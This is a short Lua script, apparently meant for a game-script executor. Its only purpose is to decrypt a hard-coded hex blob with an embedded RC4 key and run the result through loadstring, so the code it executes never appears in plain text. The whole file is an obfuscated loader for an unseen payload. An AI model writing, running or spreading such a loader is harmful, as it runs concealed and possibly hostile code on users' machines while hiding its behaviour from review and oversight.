--[[ ⚓ El Capitan on top ]]
local k="b11e1e3bc717d00f512efdf77173ba93cac1fc3d076dd59534390388e5ad7b73"
local d="09eea473016dce78013cf9c8c49e5960d67813fb88e58ab1689c724353ae642b4490882c20fd26d9b80eabb35370f92500ce4291fb087ffd448d2a0d36b8d012257bbc027eebdb88b61b4cf5b44cb6bb5c4c8c5f34e110d9bc9fd32c61da86152cd5aac04bb42435508c87e924e68b504ef355b4ec6f49c64c4e72cd5026a0a1c2e18a69c5b231fad9ba1bdd722d367f2f5c8a8733fdf6f329d437f58fcfce3f2f18097a92e344007aa993f7ac5ffc2ff2e337cc38a04c19b4e35d6f40e0bee9efaee96a8b175bc8b39dde480bac28ed19c7459117019de50907c08a741c12a4a5c0132802cb586fcd1e6d734f7d935f5d57c648aedc2184a366a2aa0320fe2fa3567fb21e64c47e12cd10c54ebba9b788caea090300a4555ad78e2d0eefb441839ce2ea6cafaad0996109e98af406a19c3890f97c2bdb33ce611e9fb84537045795dabcff91684c95b6e6c0011b459927260351d28a3bab788739f2200893bb291d2346e23a218a944b0310f0c3d9c54472a48ba6c3bd68dfb503749789fcf9d2f0cb2ae676a42d29a787d202d367a03dbc0d671d3d7ffd975a5250d49c77129518b0a0849d36e6204b3bb882fd1f1a5602f70c3353795e8a2f57dc17bbd7926c4995768a097ac14c3a2e42cae629a180fdaef8c4e857df0e49a698a40a2824a27f5e"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
